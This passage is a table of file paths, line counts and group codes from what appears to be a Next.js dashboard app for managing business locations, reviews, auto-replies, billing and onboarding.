| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-scope-selector.tsx   |   120 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-settings-helpers.ts  |    61 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-settings.tsx         |   115 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-stats-cards.tsx      |    39 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-upgrade-banner.tsx   |    34 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/unreplied-reviews-dialog.tsx    |   133 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/use-auto-reply-settings.ts      |   360 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/get-review-link-dialog.tsx   |   145 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/link-unavailable-dialog.tsx  |    44 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/poster-download-actions.tsx  |    38 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/poster-marketing-card.tsx    |    18 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/poster-preview.tsx           |   280 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/poster-style-picker.tsx      |    41 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/poster-styles.ts             |    47 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/poster-tips-card.tsx         |    23 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/share-tab.tsx                |   111 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/get-review-link-dialog/use-review-link-actions.ts   |   172 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/live-mobile-preview.tsx                             |   184 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/delete-reply-confirm-dialog.tsx     |    55 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/ready-reply-block.tsx               |    76 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-actions.tsx             |   114 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-comment.tsx             |    75 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-compact.tsx             |   278 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-full.tsx                |   145 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-header.tsx              |    69 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-helpers.ts              |    50 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-card-new.tsx                 |   130 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/review-reply-display.tsx            |    27 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/review-card-new/use-review-reply-delete.ts          |    52 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/selected-reviews-bar.tsx                            |    92 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder-actions.ts                         |    95 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder-content.tsx                        |   160 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder-preview.tsx                        |   171 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder-routing.tsx                        |   142 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder-schema.ts                          |   299 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder-variables.tsx                      |   100 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-builder.tsx                                |   381 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-manager-dialog/delete-confirm-dialog.tsx   |    55 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-manager-dialog/template-list.tsx           |    76 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-manager-dialog/template-manager-dialog.tsx |   126 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-manager-dialog/template-row-helpers.ts     |    28 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-manager-dialog/template-row.tsx            |   189 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-manager-dialog/use-template-manager.ts     |   135 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/recommended-template-banner.tsx   |   169 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/selector-notices.tsx              |    52 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/starter-templates-section.tsx     |   172 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/suggested-template-card.tsx       |   126 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/template-library-menu.tsx         |   132 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/template-selector-header.tsx      |    92 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/template-selector-helpers.ts      |   135 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/template-selector.tsx             |   176 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/use-template-labels.ts            |    31 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/template-selector/use-template-recommendations.ts   |   211 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reviews-dialogs.tsx                                            |   161 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reviews-list.tsx                                               |   176 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reviews-selection-bar.tsx                                      |   149 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reviews-side-column.tsx                                        |   226 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reviews-toolbar.tsx                                            |   151 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reviews-verdict-card.tsx                                       |   108 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/star-only-group.tsx                                            |   206 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_hooks/use-infinite-reviews.ts                                             |   285 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_hooks/use-review-selection.ts                                             |   192 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_types.ts                                                                  |   128 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/page.tsx                                                                    |   213 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/reviews-client.tsx                                                          |   442 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/reviews-loading.tsx                                                         |   109 | REV  |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/brand-dna-editor.tsx                                |   189 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/business-tab.tsx                                    |   181 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-add-form.tsx                                    |    83 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-delete-dialog.tsx                               |    67 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-empty-state.tsx                                 |    82 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-item.tsx                                        |   114 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-tab.tsx                                         |   298 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/guardrails-tab.tsx                                  |    73 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/tag-input.tsx                                       |   116 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/types.ts                                            |    66 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/use-brand-dna-form.ts                               |   203 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/voice-tab.tsx                                       |   117 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/loading.tsx                                                                |    94 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/page.tsx                                                                   |    66 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/settings/settings-client.tsx                                                        |   386 | CHAT |
| app/(dashboard)/dashboard/locations/\_components/account-sync-notices.tsx                                                    |   130 | DASH |
| app/(dashboard)/dashboard/locations/\_components/ai-insights-banner.tsx                                                      |   129 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card-footer.tsx                          |    89 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card-header.tsx                          |   179 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card-stats.tsx                           |   169 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card.tsx                                 |   121 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/helpers.ts                                              |   118 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/single-location-showcase.tsx                            |   469 | DASH |
| app/(dashboard)/dashboard/locations/\_components/command-center-card/use-performance-refresh.ts                              |    43 | DASH |
| app/(dashboard)/dashboard/locations/\_components/location-card.tsx                                                           |    42 | DASH |
| app/(dashboard)/dashboard/locations/\_components/location-claim-conflicts-notice.tsx                                         |    84 | DASH |
| app/(dashboard)/dashboard/locations/\_components/location-limit-notice.tsx                                                   |    47 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/first-sync-state.tsx                                    |    39 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/helpers.ts                                              |    47 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/locations-container.tsx                                 |   250 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/locations-empty-state.tsx                               |    76 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/locations-footer.tsx                                    |    80 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/locations-header.tsx                                    |   104 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/locations-list.tsx                                      |    80 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/locations-toolbar.tsx                                   |    60 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/token-expired-state.tsx                                 |    33 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/use-pending-accounts-refresh.ts                         |    29 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-container/use-sync-polling.ts                                     |   221 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-map/config.ts                                                     |    63 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-map/locations-map.tsx                                             |    61 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-map/use-map-markers.ts                                            |   195 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-map/use-map-script.ts                                             |   110 | DASH |
| app/(dashboard)/dashboard/locations/\_components/locations-skeleton.tsx                                                      |    60 | DASH |
| app/(dashboard)/dashboard/locations/\_components/not-live-location-card.tsx                                                  |   135 | DASH |
| app/(dashboard)/dashboard/locations/\_components/pagination.tsx                                                              |   131 | DASH |
| app/(dashboard)/dashboard/locations/\_components/profile-picker/profile-picker-account.tsx                                   |   161 | DASH |
| app/(dashboard)/dashboard/locations/\_components/profile-picker/profile-picker-dialog.tsx                                    |   165 | DASH |
| app/(dashboard)/dashboard/locations/\_components/profile-picker/use-profile-picker.ts                                        |   141 | DASH |
| app/(dashboard)/dashboard/locations/\_components/profile-score.tsx                                                           |    11 | DASH |
| app/(dashboard)/dashboard/locations/\_components/removed-locations-notice.tsx                                                |   101 | DASH |
| app/(dashboard)/dashboard/locations/\_components/sync-progress-bar.tsx                                                       |    32 | DASH |
| app/(dashboard)/dashboard/locations/error.tsx                                                                                |    75 | DASH |
| app/(dashboard)/dashboard/locations/loading.tsx                                                                              |    30 | DASH |
| app/(dashboard)/dashboard/locations/page.tsx                                                                                 |    55 | DASH |
| app/(dashboard)/dashboard/owner/\_components/data-issues-summary.tsx                                                         |    38 | DASH |
| app/(dashboard)/dashboard/owner/\_components/database-stats-summary.tsx                                                      |    90 | DASH |
| app/(dashboard)/dashboard/owner/\_components/external-links-card.tsx                                                         |    44 | DASH |
| app/(dashboard)/dashboard/owner/\_components/external-links.ts                                                               |    12 | DASH |
| app/(dashboard)/dashboard/owner/\_components/overall-health-card.tsx                                                         |    51 | DASH |
| app/(dashboard)/dashboard/owner/\_components/owner-dashboard-header.tsx                                                      |    34 | DASH |
| app/(dashboard)/dashboard/owner/\_components/owner-helpers.ts                                                                |    35 | DASH |
| app/(dashboard)/dashboard/owner/\_components/owner-quick-stats-grid.tsx                                                      |   120 | DASH |
| app/(dashboard)/dashboard/owner/\_components/quick-actions-card.tsx                                                          |    41 | DASH |
| app/(dashboard)/dashboard/owner/\_components/quick-actions.ts                                                                |    24 | DASH |
| app/(dashboard)/dashboard/owner/\_components/use-owner-stats.ts                                                              |    53 | DASH |
| app/(dashboard)/dashboard/owner/customers/\_components/customers-table.tsx                                                   |   124 | DASH |
| app/(dashboard)/dashboard/owner/customers/\_components/grant-plan-dialog.tsx                                                 |   130 | DASH |
| app/(dashboard)/dashboard/owner/customers/\_components/revoke-plan-button.tsx                                                |    64 | DASH |
| app/(dashboard)/dashboard/owner/customers/page.tsx                                                                           |    27 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/category-config.tsx                                                        |    41 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/critical-issues-alert.tsx                                                  |    22 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/data-integrity-header.tsx                                                  |    34 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/data-integrity-score-card.tsx                                              |    61 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/database-stats-grid.tsx                                                    |    94 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/integrity-helpers.ts                                                       |    47 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/issue-card.tsx                                                             |    64 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/issues-tabs.tsx                                                            |   121 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/no-issues-card.tsx                                                         |    20 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/severity-config.tsx                                                        |    25 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/severity-summary-grid.tsx                                                  |    86 | DASH |
| app/(dashboard)/dashboard/owner/data/\_components/use-data-integrity.ts                                                      |    69 | DASH |
| app/(dashboard)/dashboard/owner/data/page.tsx                                                                                |    72 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/\_components/copy-errors.ts                                                      |    34 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/\_components/diagnostic-test-row.tsx                                             |   133 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/\_components/diagnostics-runner.tsx                                              |   150 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/\_components/diagnostics-summary.tsx                                             |   161 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/ai/page.tsx                                                                      |    21 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/database/page.tsx                                                                |    21 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/enhanced/page.tsx                                                                |    22 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/google/page.tsx                                                                  |    21 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/performance/page.tsx                                                             |    22 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/security/page.tsx                                                                |    22 | DASH |
| app/(dashboard)/dashboard/owner/diagnostics/sync/page.tsx                                                                    |    21 | DASH |
| app/(dashboard)/dashboard/owner/health/\_components/health-check-card.tsx                                                    |    72 | DASH |
| app/(dashboard)/dashboard/owner/health/page.tsx                                                                              |   241 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/category-config.tsx                                                |    48 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integration-card-large.tsx                                         |    83 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integration-card.tsx                                               |    66 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integration-helpers.ts                                             |    35 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integrations-category-tabs.tsx                                     |   163 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integrations-header.tsx                                            |    45 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integrations-score-card.tsx                                        |    54 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/integrations-stats-grid.tsx                                        |    81 | DASH |
| app/(dashboard)/dashboard/owner/integrations/\_components/use-integrations-check.ts                                          |    54 | DASH |
| app/(dashboard)/dashboard/owner/integrations/page.tsx                                                                        |    45 | DASH |
| app/(dashboard)/dashboard/owner/layout.tsx                                                                                   |   230 | DASH |
| app/(dashboard)/dashboard/owner/owner-dashboard-client.tsx                                                                   |    44 | DASH |
| app/(dashboard)/dashboard/owner/page.tsx                                                                                     |    29 | DASH |
| app/(dashboard)/dashboard/page.tsx                                                                                           |    14 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search-with-selector.tsx                                     |    26 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/embedding-stats-card.tsx                              |   128 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/is-upgrade-required.ts                                |     5 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/no-results-card.tsx                                   |    22 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/search-controls-card.tsx                              |   143 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/search-header.tsx                                     |    29 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/search-results-card.tsx                               |   112 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/semantic-search-types.ts                              |    32 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/semantic-search.tsx                                   |    78 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/use-embedding-stats.ts                                |    94 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/use-semantic-search.ts                                |   107 | DASH |
| app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/use-upgrade-toast.ts                                  |    29 | DASH |
| app/(dashboard)/dashboard/semantic-search/page.tsx                                                                           |    69 | DASH |
| app/(dashboard)/dashboard/settings/\_components/billing-add-location-dialog.tsx                                              |    88 | DASH |
| app/(dashboard)/dashboard/settings/\_components/billing-free-quotas.tsx                                                      |    71 | DASH |
| app/(dashboard)/dashboard/settings/\_components/billing-plan-features.tsx                                                    |    72 | DASH |
| app/(dashboard)/dashboard/settings/\_components/billing-section.tsx                                                          |   282 | DASH |
| app/(dashboard)/dashboard/settings/\_components/connected-section.tsx                                                        |    24 | DASH |
| app/(dashboard)/dashboard/settings/\_components/delete-account-section.tsx                                                   |   159 | DASH |
| app/(dashboard)/dashboard/settings/\_components/google-account-row.tsx                                                       |   108 | DASH |
| app/(dashboard)/dashboard/settings/\_components/google-connection-card.tsx                                                   |   239 | DASH |
| app/(dashboard)/dashboard/settings/\_components/notifications-tab.tsx                                                        |   268 | DASH |
| app/(dashboard)/dashboard/settings/\_components/profile-section.tsx                                                          |   320 | DASH |
| app/(dashboard)/dashboard/settings/\_components/security-section.tsx                                                         |   228 | DASH |
| app/(dashboard)/dashboard/settings/\_components/settings-nav.tsx                                                             |   158 | DASH |
| app/(dashboard)/dashboard/settings/\_components/settings-skeleton.tsx                                                        |    64 | DASH |
| app/(dashboard)/dashboard/settings/error.tsx                                                                                 |    45 | DASH |
| app/(dashboard)/dashboard/settings/loading.tsx                                                                               |     5 | DASH |
| app/(dashboard)/dashboard/settings/page.tsx                                                                                  |    11 | DASH |
| app/(dashboard)/dashboard/settings/settings-client.tsx                                                                       |   350 | DASH |
| app/(dashboard)/layout-client.tsx                                                                                            |    73 | DASH |
| app/(dashboard)/layout.tsx                                                                                                   |   156 | DASH |
| app/about/about-content.tsx                                                                                                  |   126 | PUB  |
| app/about/page.tsx                                                                                                           |    30 | PUB  |
| app/actions/account-profile.ts                                                                                               |   244 | ACTA |
| app/actions/account-security.ts                                                                                              |   112 | ACTA |
| app/actions/agent-tool-actions.ts                                                                                            |   572 | ACTB |
| app/actions/ai-description.ts                                                                                                |   218 | ACTB |
| app/actions/ai-reply.ts                                                                                                      |    84 | ACTB |
| app/actions/analytics/advanced/sentiment.ts                                                                                  |    85 | ACTB |
| app/actions/analytics/index.ts                                                                                               |     6 | ACTB |
| app/actions/analytics/shared/helpers.ts                                                                                      |    50 | ACTB |
| app/actions/analytics/shared/schemas.ts                                                                                      |    19 | ACTB |
| app/actions/analytics/shared/sentiment-summary.ts                                                                            |   149 | ACTB |
| app/actions/analytics/shared/types.ts                                                                                        |    17 | ACTB |
| app/actions/assistant-reports/action-plan-loader.ts                                                                          |    91 | ACTB |
| app/actions/assistant-reports/ai-loaders.ts                                                                                  |   131 | ACTB |
| app/actions/assistant-reports/data-loaders.ts                                                                                |   126 | ACTB |
| app/actions/assistant-reports/event-loader.ts                                                                                |    95 | ACTB |
| app/actions/assistant-reports/factory.ts                                                                                     |   133 | ACTB |
| app/actions/assistant-reports/index.ts                                                                                       |   103 | ACTB |
| app/actions/assistant-reports/monthly-loader.ts                                                                              |    94 | ACTB |
| app/actions/attributes.ts                                                                                                    |   979 | ACTB |
| app/actions/auth.ts                                                                                                          |   600 | ACTA |
| app/actions/auto-reply.ts                                                                                                    |   288 | ACTB |
| app/actions/brand-dna.ts                                                                                                     |   304 | ACTB |
| app/actions/chat.ts                                                                                                          |   602 | ACTB |
| app/actions/contact.ts                                                                                                       |    75 | ACTA |
| app/actions/delete-account.ts                                                                                                |    65 | ACTA |
| app/actions/embeddings.ts                                                                                                    |   555 | ACTB |
| app/actions/insights.ts                                                                                                      |   415 | ACTB |
| app/actions/keyword-preferences.ts                                                                                           |    67 | ACTA |
| app/actions/knowledge-base.ts                                                                                                |  1502 | ACTB |
| app/actions/listings.ts                                                                                                      |    64 | ACTB |
| app/actions/location-claim-conflicts.ts                                                                                      |    38 | ACTA |
| app/actions/location-settings.ts                                                                                             |   166 | ACTA |
| app/actions/log-client-error.ts                                                                                              |    61 | ACTA |
| app/actions/media.ts                                                                                                         |   401 | ACTB |
| app/actions/notification-settings.ts                                                                                         |   186 | ACTA |
| app/actions/optimize-template.ts                                                                                             |   168 | ACTB |
| app/actions/owner/all-locations.ts                                                                                           |    45 | ACTA |
| app/actions/owner/diagnostics.ts                                                                                             |  2066 | ACTA |
| app/actions/owner/owner-health.ts                                                                                            |  1396 | ACTA |
| app/actions/owner/plan-grants.ts                                                                                             |   170 | ACTA |
| app/actions/posts.ts                                                                                                         |   507 | ACTB |
| app/actions/profile-picker.ts                                                                                                |   163 | ACTA |
| app/actions/profile-save.ts                                                                                                  |    33 | ACTA |
| app/actions/public-chat.ts                                                                                                   |   208 | ACTA |
| app/actions/removed-locations.ts                                                                                             |   166 | ACTA |
| app/actions/review-bulk-thanks.ts                                                                                            |   119 | ACTB |
| app/actions/review-templates.ts                                                                                              |   379 | ACTB |
| app/actions/reviews.ts                                                                                                       |   873 | ACTB |
| app/actions/search.ts                                                                                                        |   289 | ACTB |
| app/actions/stripe.ts                                                                                                        |   329 | ACTA |
| app/actions/subscription.ts                                                                                                  |    19 | ACTA |
| app/actions/sync-enhanced.ts                                                                                                 |   374 | ACTB |
| app/alternatives/[tool]/page.tsx                                                                                             |   210 | PUB  |
| app/alternatives/alternatives.ts                                                                                             |   348 | PUB  |
| app/api/chat/public/route.ts                                                                                                 |   459 | API  |
| app/api/chat/route.ts                                                                                                        |  1391 | API  |
| app/api/health/route.ts                                                                                                      |   291 | API  |
| app/api/inngest/route.ts                                                                                                     |   122 | API  |
| app/api/internal/sync-google-categories/route.ts                                                                             |   188 | API  |
| app/api/places/business-autocomplete/route.ts                                                                                |    73 | API  |
| app/api/places/venue-check/route.ts                                                                                          |   214 | API  |
| app/api/semantic-search/route.ts                                                                                             |   271 | API  |
| app/api/status/route.ts                                                                                                      |   244 | API  |
| app/api/webhooks/stripe/route.ts                                                                                             |   624 | API  |
| app/auth/callback/route.ts                                                                                                   |   123 | API  |
| app/auth/supabase/route.ts                                                                                                   |    30 | API  |
| app/blog/[slug]/page.tsx                                                                                                     |   199 | PUB  |
| app/blog/page.tsx                                                                                                            |    89 | PUB  |
| app/changelog/changelog.css                                                                                                  |     1 | PUB  |
| app/changelog/page.tsx                                                                                                       |    43 | PUB  |
| app/compare/[slug]/\_components/feature-cell.tsx                                                                             |    75 | PUB  |
| app/compare/[slug]/page.tsx                                                                                                  |   265 | PUB  |
| app/compare/comparisons.ts                                                                                                   |   634 | PUB  |
| app/compare/page.tsx                                                                                                         |   124 | PUB  |
| app/contact/contact-agency-fields.tsx                                                                                        |   101 | PUB  |
| app/contact/contact-content.tsx                                                                                              |   133 | PUB  |
| app/contact/contact-form.tsx                                                                                                 |   237 | PUB  |
| app/contact/page.tsx                                                                                                         |    41 | PUB  |
| app/data/account-sync-notices.ts                                                                                             |    31 | DATA |
| app/data/action-plan-source.ts                                                                                               |    62 | DATA |
| app/data/assistant-reports.ts                                                                                                |   133 | DATA |
| app/data/audit-report-facts.ts                                                                                               |   186 | DATA |
| app/data/audit.ts                                                                                                            |   255 | DATA |
| app/data/category-check-source.ts                                                                                            |    37 | DATA |
| app/data/category-suggestions.ts                                                                                             |    80 | DATA |
| app/data/google-accounts.ts                                                                                                  |    35 | DATA |
| app/data/insights.ts                                                                                                         |   242 | DATA |
| app/data/keyword-profile-texts.ts                                                                                            |    48 | DATA |
| app/data/listings.ts                                                                                                         |    37 | DATA |
| app/data/location-limit.ts                                                                                                   |   102 | DATA |
| app/data/locations.ts                                                                                                        |   563 | DATA |
| app/data/media.ts                                                                                                            |    87 | DATA |
| app/data/monthly-report-source.ts                                                                                            |   218 | DATA |
| app/data/overview-hub.ts                                                                                                     |   143 | DATA |
| app/data/overview-reasons.ts                                                                                                 |   140 | DATA |
| app/data/overview.ts                                                                                                         |    73 | DATA |
| app/data/posting-plan-source.ts                                                                                              |    92 | DATA |
| app/data/posts.ts                                                                                                            |   278 | DATA |
| app/data/profile-completeness.ts                                                                                             |    96 | DATA |
| app/data/review-analysis-source.ts                                                                                           |    88 | DATA |
| app/data/review-stats.ts                                                                                                     |   122 | DATA |
| app/data/review-triage.ts                                                                                                    |   122 | DATA |
| app/data/reviews.ts                                                                                                          |   223 | DATA |
| app/data/search-terms-report-source.ts                                                                                       |   101 | DATA |
| app/data/settings.ts                                                                                                         |   161 | DATA |
| app/data/subscription.ts                                                                                                     |   196 | DATA |
| app/error.tsx                                                                                                                |   170 | API  |
| app/faq/page.tsx                                                                                                             |    80 | PUB  |
| app/features/features-content.tsx                                                                                            |   213 | PUB  |
| app/features/page.tsx                                                                                                        |    30 | PUB  |
| app/forgot-password/page.tsx                                                                                                 |    21 | PUB  |
| app/global-error.tsx                                                                                                         |   142 | API  |
| app/globals.css                                                                                                              |    26 | API  |
| app/layout.tsx                                                                                                               |   166 | API  |
| app/login/page.tsx                                                                                                           |    21 | PUB  |
| app/not-found.tsx                                                                                                            |    78 | API  |
| app/onboarding/\_components/business-type-step.tsx                                                                           |   188 | DATA |
| app/onboarding/\_components/connect-google-step.tsx                                                                          |   213 | DATA |
| app/onboarding/\_components/handle-sync-complete.ts                                                                          |   146 | DATA |
| app/onboarding/\_components/index.ts                                                                                         |     6 | DATA |
| app/onboarding/\_components/onboarding-progress-bar.tsx                                                                      |   132 | DATA |
| app/onboarding/\_components/onboarding-side-panel.tsx                                                                        |   147 | DATA |
| app/onboarding/\_components/stat-card.tsx                                                                                    |    35 | DATA |
| app/onboarding/\_components/status-message.tsx                                                                               |    76 | DATA |
| app/onboarding/\_components/sync-progress-display.tsx                                                                        |   235 | DATA |
| app/onboarding/\_components/use-onboarding-actions.ts                                                                        |   151 | DATA |
| app/onboarding/\_components/use-onboarding-guard.ts                                                                          |    96 | DATA |
| app/onboarding/\_components/use-onboarding-sync.ts                                                                           |   396 | DATA |
